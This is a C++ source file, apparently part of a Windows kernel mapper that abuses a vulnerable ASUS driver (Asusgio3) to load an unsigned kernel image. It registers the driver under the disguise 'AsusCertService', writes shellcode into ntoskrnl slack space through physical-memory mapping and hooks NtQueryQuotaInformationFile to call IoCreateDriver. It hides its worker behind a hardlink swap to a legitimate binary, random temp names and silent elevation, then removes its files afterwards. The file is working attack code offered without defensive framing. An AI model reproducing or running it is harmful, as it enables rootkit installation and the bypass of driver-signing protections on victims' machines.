        const uint32_t hookInPage = rvaHook & 0xFFFu;
        if (std::memcmp(hp + hookInPage, hookBytes, 5) != 0) {
            err = L"hook bytes differ from disk image";
            goto done;
        }
    }

    for (uint32_t rvaSlack : slackList) {
        err.clear();
        mSlack = {};
        uint64_t biasSlack = 0;
        const uint64_t physSlackPage = ks.physRva0 + (rvaSlack & ~0xFFFu);
        if (!map_phys_view(dev, physSlackPage, 0x1000, mSlack, biasSlack) || !is_user_view(mSlack.va)) {
            unmap_phys(dev, mSlack);
            continue;
        }
        uint8_t* hp = reinterpret_cast<uint8_t*>(static_cast<uintptr_t>(mHook.va + biasHook));
        uint8_t* sp = reinterpret_cast<uint8_t*>(static_cast<uintptr_t>(mSlack.va + biasSlack));
        const uint32_t hookInPage = rvaHook & 0xFFFu;
        const uint32_t slackInPage = rvaSlack & 0xFFFu;
        bool empty = true;
        for (uint32_t i = 0; i < SLACK_LEN; ++i) {
            if (sp[slackInPage + i] != 0) { empty = false; break; }
        }
        if (!empty) {
            
            unmap_phys(dev, mSlack);
            continue;
        }
        uint8_t savedHook[5]{};
        std::memcpy(savedHook, hp + hookInPage, 5);

        
        std::memcpy(sp + slackInPage, RRS_SC_BYTES, RRS_SC_SIZE);
        {
            uint8_t* cfg = sp + slackInPage + RRS_SC_CFG;
            uint64_t userBuf = reinterpret_cast<uint64_t>(payload);
            uint32_t rvaCfg = rvaSlack + RRS_SC_CFG;
            uint32_t val = 0;
            std::memcpy(cfg + 0x00, &userBuf, 8);
            std::memcpy(cfg + 0x08, &rvaCfg, 4);
            std::memcpy(cfg + 0x0C, &rvaAlloc, 4);
            std::memcpy(cfg + 0x10, &rvaIocDev, 4);
            std::memcpy(cfg + 0x14, &rrkPe.sizeOfImage, 4);
            std::memcpy(cfg + 0x18, &rrkPe.entryRva, 4);
            std::memcpy(cfg + 0x1C, &rvaCurProc, 4);
            std::memcpy(cfg + 0x20, &rvaMmCopy, 4);
            std::memcpy(cfg + 0x24, &val, 4);
            std::memcpy(cfg + 0x28, &payloadSize, 4);
            std::memcpy(cfg + 0x2C, &allocFlags, 4);
        }

        
        {
            uint8_t jmp[5];
            jmp[0] = 0xE9;
            int32_t rel = static_cast<int32_t>(rvaSlack) - static_cast<int32_t>(rvaHook + 5);
            std::memcpy(jmp + 1, &rel, 4);
            std::memcpy(hp + hookInPage, jmp, 5);
            MemoryBarrier();
        }

        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        PFN_NT_QUOTA pfn = ntdll ? reinterpret_cast<PFN_NT_QUOTA>(GetProcAddress(ntdll, "NtQueryQuotaInformationFile")) : nullptr;
        LONG st = static_cast<LONG>(0xC0000001u);
        if (pfn) {
            st = pfn(nullptr, nullptr, nullptr, 0, FALSE, nullptr, 0, nullptr, FALSE);
            wlog(L"syscall status " + hexw(static_cast<unsigned long>(st)) + L" slack=" + hexw(rvaSlack));
        } else {
            err = L"NtQueryQuotaInformationFile not exported by ntdll";
        }

        
        std::memcpy(hp + hookInPage, savedHook, 5);
        MemoryBarrier();
        std::memset(sp + slackInPage, 0, SLACK_LEN);
        MemoryBarrier();
        unmap_phys(dev, mSlack);

        if (!pfn) break;
        if (st != 0) {
            err = L"IoCreateDriver status " + hexw(static_cast<unsigned long>(st));
            break;
        }
        std::wstring terr;
        if (!test_rrbus(shortName, terr)) { err = terr; break; }
        ok = true;
        break;
    }
    if (!ok && err.empty()) err = L"no usable physical executable slack";

done:
    unmap_phys(dev, mSlack);
    unmap_phys(dev, mHook);
    VirtualFree(payload, 0, MEM_RELEASE);
    return ok;
}

bool cleanup_service(const std::wstring& asioPath) {
    bool ok = true;
    if (PFN_NT_UNLOAD_DRIVER unload = ntdll_unload_driver()) {
        std::wstring nt = g_service_nt;
        UniStr us{ static_cast<USHORT>(nt.size() * 2), static_cast<USHORT>((nt.size() + 1) * 2), &nt[0] };
        LONG st = unload(&us);
        
        if (st != 0 && static_cast<uint32_t>(st) != 0xC0000034u) ok = false;
    }
    if (!g_service_key.empty()) RegDeleteTreeW(HKEY_LOCAL_MACHINE, g_service_key.c_str());
    (void)asioPath;
    return ok;
}

bool register_and_load(const std::wstring& asioPath, std::wstring& err) {
    if (g_service_key.empty()) { err = L"service name not initialized"; return false; }
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, g_service_key.c_str());
    HKEY key = nullptr;
    LONG rc = RegCreateKeyExW(HKEY_LOCAL_MACHINE, g_service_key.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &key, nullptr);
    if (rc != ERROR_SUCCESS) { err = L"RegCreateKeyEx failed: " + hexw(rc); return false; }
    std::wstring image = L"\\??\\" + asioPath;
    DWORD type = 1, start = 3;
    bool ok = true;
    ok = ok && RegSetValueExW(key, L"ImagePath", 0, REG_EXPAND_SZ,
        reinterpret_cast<const BYTE*>(image.c_str()), static_cast<DWORD>((image.size() + 1) * sizeof(wchar_t))) == ERROR_SUCCESS;
    ok = ok && RegSetValueExW(key, L"Type", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&type), sizeof(type)) == ERROR_SUCCESS;
    ok = ok && RegSetValueExW(key, L"Start", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&start), sizeof(start)) == ERROR_SUCCESS;
    RegCloseKey(key);
    if (!ok) { err = L"RegSetValueEx failed"; cleanup_service(asioPath); return false; }

    enable_privilege(L"SeLoadDriverPrivilege");
    PFN_NT_LOAD_DRIVER load = ntdll_load_driver();
    if (!load) { err = L"NtLoadDriver not exported by ntdll"; cleanup_service(asioPath); return false; }
    std::wstring nt = g_service_nt;
    UniStr us{ static_cast<USHORT>(nt.size() * 2), static_cast<USHORT>((nt.size() + 1) * 2), &nt[0] };
    LONG st = load(&us);
    if (st != 0) {
        err = L"driver transport load status " + hexw(static_cast<unsigned long>(st));
        cleanup_service(asioPath);
        return false;
    }
    return true;
}

bool delete_running_link(const std::wstring& path) {
    if (DeleteFileW(path.c_str())) return true;
    
    HANDLE h = CreateFileW(path.c_str(), DELETE, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, FILE_FLAG_OPEN_REPARSE_POINT, nullptr);
    if (h != INVALID_HANDLE_VALUE) {
        FILE_DISPOSITION_INFO di{ TRUE };
        SetFileInformationByHandle(h, FileDispositionInfo, &di, sizeof(di));
        CloseHandle(h);
    }
    return GetFileAttributesW(path.c_str()) == INVALID_FILE_ATTRIBUTES;
}

bool run_worker(const std::wstring& dir, const std::wstring& linkPath, const std::wstring& runnerPath,
                const std::wstring& legitPath, const std::wstring& shortName,
                std::wstring& result, std::wstring& err) {
    std::wstring startName = L"Local\\ev_" + random_hex(18);
    std::wstring doneName  = L"Local\\ev_" + random_hex(18);
    (void)runnerPath;
    HANDLE evStart = CreateEventW(nullptr, FALSE, FALSE, startName.c_str());
    HANDLE evDone = CreateEventW(nullptr, FALSE, FALSE, doneName.c_str());
    if (!evStart || !evDone) {
        if (evStart) CloseHandle(evStart);
        if (evDone) CloseHandle(evDone);
        err = L"CreateEvent failed: " + hexw(GetLastError());
        return false;
    }
    std::wstring statusPath = dir + L"\\status.txt";
    const std::wstring movedPath = dir + L"\\" + random_hex(10) + L".exe";
    DeleteFileW(statusPath.c_str());

    bool ok = false;
    PROCESS_INFORMATION pi{};
    std::wstring cmd = L"\"" + linkPath + L"\" --rr-worker \"" + startName + L"\" \"" + doneName + L"\" \"" + statusPath + L"\" \"" + shortName + L"\"";
    std::vector<wchar_t> cmdBuf(cmd.begin(), cmd.end());
    cmdBuf.push_back(0);
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    BOOL created = CreateProcessW(linkPath.c_str(), cmdBuf.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW | NORMAL_PRIORITY_CLASS, nullptr, dir.c_str(), &si, &pi);
    if (!created) {
        err = L"CreateProcess worker failed: " + hexw(GetLastError());
        goto cleanup;
    }
    if (WaitForSingleObject(evStart, 15000) != WAIT_OBJECT_0) {
        err = L"worker did not reach ready state";
        goto cleanup;
    }
    
    
    
    
    DeleteFileW(movedPath.c_str());
    if (!MoveFileExW(linkPath.c_str(), movedPath.c_str(), 0)) {
        if (!delete_running_link(linkPath)) {
            err = L"MoveFileEx(hardlink) failed: " + hexw(GetLastError());
            goto cleanup;
        }
    }
    if (!CreateHardLinkW(linkPath.c_str(), legitPath.c_str(), nullptr)) {
        err = L"CreateHardLink(legit) failed: " + hexw(GetLastError());
        goto cleanup;
    }
    SetEvent(evDone);
    if (WaitForSingleObject(pi.hProcess, 45000) == WAIT_TIMEOUT) {
        err = L"worker timeout";
        TerminateProcess(pi.hProcess, 99);
        WaitForSingleObject(pi.hProcess, 2000);
        goto cleanup;
    }
    {
        DWORD code = 1;
        GetExitCodeProcess(pi.hProcess, &code);
        std::vector<uint8_t> raw;
        if (read_file(statusPath, raw) && raw.size() >= 2) {
            result.assign(reinterpret_cast<const wchar_t*>(raw.data()), raw.size() / sizeof(wchar_t));
        }
        if (code == 0) ok = true;
        else if (err.empty()) err = L"worker exit code " + hexw(code);
    }
cleanup:
    SetEvent(evDone);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    CloseHandle(evStart);
    CloseHandle(evDone);
    DeleteFileW(movedPath.c_str());
    return ok;
}

} 



bool self_test(std::wstring& report) {
    report.clear();
    bool ok = true;
    wchar_t sysdir[MAX_PATH]{};
    if (!GetSystemDirectoryW(sysdir, MAX_PATH)) { report = L"GetSystemDirectory failed\n"; return false; }
    std::vector<uint8_t> ntDisk;
    if (!read_file(std::wstring(sysdir) + L"\\ntoskrnl.exe", ntDisk)) { report = L"cannot read ntoskrnl.exe\n"; return false; }
    PeFile nt;
    if (!nt.parse(ntDisk.data(), ntDisk.size())) { report = L"bad ntoskrnl PE\n"; return false; }
    const uint32_t rvaHook = nt.export_rva("NtQueryQuotaInformationFile");
    uint32_t rvaAlloc = nt.export_rva("ExAllocatePool2");
    uint32_t allocFlags = 0x80u;
    if (!rvaAlloc) { rvaAlloc = nt.export_rva("ExAllocatePoolWithTag"); allocFlags = 0u; }
    const uint32_t rvaIocDev = nt.export_rva("IoCreateDriver");
    const uint32_t rvaCurProc = nt.export_rva("PsGetCurrentProcess");
    const uint32_t rvaMmCopy = nt.export_rva("MmCopyVirtualMemory");
    auto line = [&](const wchar_t* k, uint32_t v) {
        report += k; report += L"="; report += hexw(v); report += L"\n";
    };
    line(L"rva_hook", rvaHook);
    line(L"rva_alloc", rvaAlloc);
    line(L"alloc_flags", allocFlags);
    line(L"rva_iocdev", rvaIocDev);
    line(L"rva_curproc", rvaCurProc);
    line(L"rva_mmcpy", rvaMmCopy);
    ok = ok && rvaHook && rvaAlloc && rvaIocDev && rvaCurProc && rvaMmCopy;

    const uint32_t rvaScan = kernel_scan_rva(rvaHook);
    line(L"rva_scan", rvaScan);
    uint32_t pageOff = nt.rva2off(rvaScan);
    bool scanPageOk = pageOff != UINT32_MAX && pageOff + 0x1000 <= ntDisk.size();

    std::vector<uint32_t> slackList;
    std::wstring slackErr;
    bool slackFound = find_slack_candidates(nt, ntDisk, rvaHook, slackList, slackErr);
    uint32_t firstSlack = slackFound ? slackList[0] : 0;
    line(L"rva_slack_first", firstSlack);
    line(L"slack_candidates", static_cast<uint32_t>(slackList.size()));
    bool slackZero = slackFound &&
        image_zero_in_section(nt, ntDisk, firstSlack, SLACK_LEN);
    if (!slackFound) { report += L"slack_error="; report += slackErr; report += L"\n"; }

    uint32_t hookOff = nt.rva2off(rvaHook);
    bool hookValid = hookOff != UINT32_MAX && hookOff + 5 <= ntDisk.size();
    bool rel32Ok = slackFound &&
        (static_cast<int32_t>(firstSlack) - static_cast<int32_t>(rvaHook + 5)) > 0;
    bool stubCfgRel = RRS_SC_SIZE > 0x30 && RRS_SC_CFG > 0x18 &&
        RRS_SC_BYTES[0x11] == 0x4c && RRS_SC_BYTES[0x12] == 0x8d && RRS_SC_BYTES[0x13] == 0x3d &&
        rd32(RRS_SC_BYTES + 0x14) == (RRS_SC_CFG - 0x18) &&
        RRS_SC_BYTES[0x2c] == 0x41 && RRS_SC_BYTES[0x2d] == 0x8b &&
        RRS_SC_BYTES[0x2e] == 0x4f && RRS_SC_BYTES[0x2f] == 0x2c;
    report += L"stub_cfg_rel="; report += stubCfgRel ? L"1\n" : L"0\n";
    report += L"slack_zero="; report += slackZero ? L"1\n" : L"0\n";
    report += L"hook_bytes="; report += hookValid ? L"1\n" : L"0\n";
    report += L"scan_page="; report += scanPageOk ? L"1\n" : L"0\n";
    ok = ok && stubCfgRel && slackZero && hookValid && rel32Ok && scanPageOk;

    const void* rrkData = nullptr; size_t rrkSize = 0;
    if (!load_rcdata(RCDATA_RRK, rrkData, rrkSize)) { report += L"rrk resource missing\n"; return false; }
    PeFile rrk;
    if (!rrk.parse(reinterpret_cast<const uint8_t*>(rrkData), rrkSize)) { report += L"bad rrk PE\n"; return false; }
    std::vector<uint8_t> flat;
    flatten_pe(rrk, flat);
    const bool nameSlots = count_wide_literal(flat, DEVICE_PLACEHOLDER) == 1 &&
                           count_wide_literal(flat, SYMLINK_PLACEHOLDER) == 1;
    report += L"rrk_name_slots="; report += nameSlots ? L"1\n" : L"0\n";
    std::vector<IatFix> fixups;
    std::wstring ierr;
    bool impOk = collect_imports(rrk, nt, fixups, ierr);
    uint32_t payloadSize = rrk.sizeOfImage + 8 + static_cast<uint32_t>(fixups.size()) * 8;
    line(L"rrk_size", rrk.sizeOfImage);
    line(L"rrk_entry", rrk.entryRva);
    line(L"rrk_iat", static_cast<uint32_t>(fixups.size()));
    line(L"payload_size", payloadSize);
    bool iatInImage = true;
    for (const auto& f : fixups) if (f.iatRva + 8 > rrk.sizeOfImage || !f.exportRva) iatInImage = false;
    ok = ok && impOk && nameSlots && rrk.sizeOfImage == 0x6000u && rrk.entryRva >= 0x1000u && rrk.entryRva < 0x6000u && fixups.size() == 11u &&
         payloadSize == 0x6060u && iatInImage;
    if (!impOk) { report += L"import error: "; report += ierr; report += L"\n"; }
    report += ok ? L"RESULT=OK\n" : L"RESULT=FAIL\n";
    return ok;
}

static std::wstring boot_report_path() {
    wchar_t tmp[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmp)) return {};
    return std::wstring(tmp) + L"wupd.tmp";
}

static bool read_text_file(const std::wstring& path, std::wstring& out) {
    out.clear();
    std::vector<uint8_t> raw;
    if (!read_file(path, raw) || raw.size() < 2) return false;
    out.assign(reinterpret_cast<const wchar_t*>(raw.data()), raw.size() / sizeof(wchar_t));
    return true;
}

static bool parse_device_line(const std::wstring& text, std::wstring& out) {
    size_t pos = 0;
    while (pos <= text.size()) {
        size_t end = text.find(L'\n', pos);
        if (end == std::wstring::npos) end = text.size();
        std::wstring line = text.substr(pos, end - pos);
        if (!line.empty() && line.back() == L'\r') line.pop_back();
        const std::wstring prefix = L"DEV=";
        if (line.compare(0, prefix.size(), prefix) == 0 && line.size() > prefix.size()) {
            out = line.substr(prefix.size());
            return true;
        }
        if (end == text.size()) break;
        pos = end + 1;
    }
    return false;
}

static bool bootstrap_impl(std::wstring& report) {
    report.clear();
    if (!is_elevated()) {
        
        
        
        wchar_t self[MAX_PATH]{};
        if (!GetModuleFileNameW(nullptr, self, MAX_PATH)) {
            report = L"GetModuleFileName failed";
            return false;
        }
        const std::wstring reportPath = boot_report_path();
        if (!reportPath.empty()) DeleteFileW(reportPath.c_str());
        SHELLEXECUTEINFOW sei{};
        sei.cbSize = sizeof(sei);
        sei.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI;
        sei.lpVerb = L"runas";
        sei.lpFile = self;
        sei.lpParameters = L"--rr-map";
        sei.nShow = SW_HIDE;
        if (!ShellExecuteExW(&sei) || !sei.hProcess) {
            report = L"elevation failed/cancelled: " + hexw(GetLastError());
            return false;
        }
        WaitForSingleObject(sei.hProcess, 120000);
        CloseHandle(sei.hProcess);
        std::wstring helperLog;
        read_text_file(reportPath, helperLog);
        std::wstring name;
        if (parse_device_line(helperLog, name)) {
            g_device_short = name;
            g_device_name = L"\\Device\\" + name;
            report = L"device mapped by elevated helper";
            if (!helperLog.empty()) { report += L"\n"; report += helperLog; }
            return true;
        }
        report = L"elevated mapper finished without device";
        if (!helperLog.empty()) { report += L"\n"; report += helperLog; }
        return false;
    }

    const void* asioData = nullptr; size_t asioSize = 0;
    const void* asusData = nullptr; size_t asusSize = 0;
    if (!load_rcdata(RCDATA_ASIO3, asioData, asioSize) || !load_rcdata(RCDATA_ASUS, asusData, asusSize)) {
        report = L"embedded resources missing";
        return false;
    }

    
    
    std::wstring serviceName = L"AsusCertService";
    {
        HKEY probe = nullptr;
        std::wstring key = L"SYSTEM\\CurrentControlSet\\Services\\" + serviceName;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, key.c_str(), 0, KEY_READ, &probe) == ERROR_SUCCESS) {
            RegCloseKey(probe);
            serviceName += random_hex(4);
        }
    }
    g_service_key = L"SYSTEM\\CurrentControlSet\\Services\\" + serviceName;
    g_service_nt  = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + serviceName;

    const std::wstring shortName = L"Df" + random_hex(12);
    wchar_t self[MAX_PATH]{};
    if (!GetModuleFileNameW(nullptr, self, MAX_PATH)) { report = L"GetModuleFileName failed"; return false; }
    wchar_t tmp[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmp)) { report = L"GetTempPath failed"; return false; }
    std::wstring dir = std::wstring(tmp) + L"m_" + random_hex(14);
    if (!CreateDirectoryW(dir.c_str(), nullptr) && GetLastError() != ERROR_ALREADY_EXISTS) {
        report = L"CreateDirectory failed: " + hexw(GetLastError());
        return false;
    }
    const std::wstring asioPath = dir + L"\\" + random_hex(10) + L".sys";
    const std::wstring legitPath = dir + L"\\" + random_hex(10) + L".dat";
    const std::wstring linkPath = dir + L"AsusCertService.exe";
    const std::wstring runnerPath = dir + L"\\" + random_hex(10) + L".exe";
    const std::wstring statusPath = dir + L"\\st.dat";

    bool loaded = false, success = false;
    std::wstring workerResult, err;
    if (!write_file(asioPath, asioData, asioSize)) { report = L"cannot write transport image"; goto cleanup_files; }
    if (!write_file(legitPath, asusData, asusSize)) { report = L"cannot write legit image"; goto cleanup_files; }
    if (!CopyFileW(self, runnerPath.c_str(), FALSE)) { report = L"cannot copy runner: " + hexw(GetLastError()); goto cleanup_files; }
    if (!CreateHardLinkW(linkPath.c_str(), runnerPath.c_str(), nullptr)) {
        report = L"CreateHardLink(worker) failed: " + hexw(GetLastError());
        goto cleanup_files;
    }

    if (!register_and_load(asioPath, err)) { report = err; goto cleanup_files; }
    loaded = true;

    success = run_worker(dir, linkPath, runnerPath, legitPath, shortName, workerResult, err);
    if (!success && err.empty()) err = L"worker failed";
    report = err;

cleanup_files:
    if (loaded) cleanup_service(asioPath);
    DeleteFileW(statusPath.c_str());
    DeleteFileW(linkPath.c_str());
    DeleteFileW(runnerPath.c_str());
    DeleteFileW(legitPath.c_str());
    DeleteFileW(asioPath.c_str());
    RemoveDirectoryW(dir.c_str());
    if (!workerResult.empty()) {
        if (!report.empty()) report += L"\n";
        report += workerResult;
    }
    if (success) {
        g_device_short = shortName;
        g_device_name = L"\\Device\\" + shortName;
        if (!report.empty()) report += L"\n";
        report += L"DEV=" + shortName + L"\n";
    }
    return success;
}

bool bootstrap(std::wstring& report) {
    bool ok = bootstrap_impl(report);
    const std::wstring path = boot_report_path();
    if (!path.empty()) {
        std::vector<wchar_t> wide(report.begin(), report.end());
        write_file(path, wide.data(), wide.size() * sizeof(wchar_t));
    }
    return ok;
}

const std::wstring& device_name() { return g_device_short; }

int worker_main(const char* cmdline) {
    (void)cmdline;
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
    if (!argv) return 90;
    std::wstring startEvt, doneEvt, shortName;
    if (argc >= 5) {
        startEvt = argv[2];
        doneEvt = argv[3];
        g_worker_status_path = argv[4];
    }
    if (argc >= 6) shortName = argv[5];
    LocalFree(argv);
    if (g_worker_status_path.empty()) return 91;
    if (shortName.empty()) return 92;

    g_worker_log.clear();
    wlog(L"worker start");

    
    HANDLE hStart = OpenEventW(EVENT_MODIFY_STATE, FALSE, startEvt.c_str());
    if (hStart) { SetEvent(hStart); CloseHandle(hStart); }
    HANDLE hDone = OpenEventW(SYNCHRONIZE, FALSE, doneEvt.c_str());
    if (!hDone || WaitForSingleObject(hDone, 15000) != WAIT_OBJECT_0) {
        if (hDone) CloseHandle(hDone);
        wlog(L"ERROR wait swap");
        return 2;
    }
    CloseHandle(hDone);
    wlog(L"hardlink swapped");

    HANDLE dev = CreateFileW(L"\\\\.\\Asusgio3", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (dev == INVALID_HANDLE_VALUE) {
        wlog(L"ERROR open transport device: " + hexw(GetLastError()));
        return 3;
    }
    wlog(L"transport device open");

    const void* rrkData = nullptr; size_t rrkSize = 0;
    if (!load_rcdata(RCDATA_RRK, rrkData, rrkSize)) {
        wlog(L"ERROR kernel image resource missing");
        CloseHandle(dev);
        return 4;
    }

    std::wstring err;
    bool ok = inject_kernel(dev, rrkData, rrkSize, shortName, err);
    CloseHandle(dev);

    if (ok) { wlog(L"OK kernel mapped, device validated"); return 0; }
    wlog(L"ERROR " + err);
    return 1;
}

} 
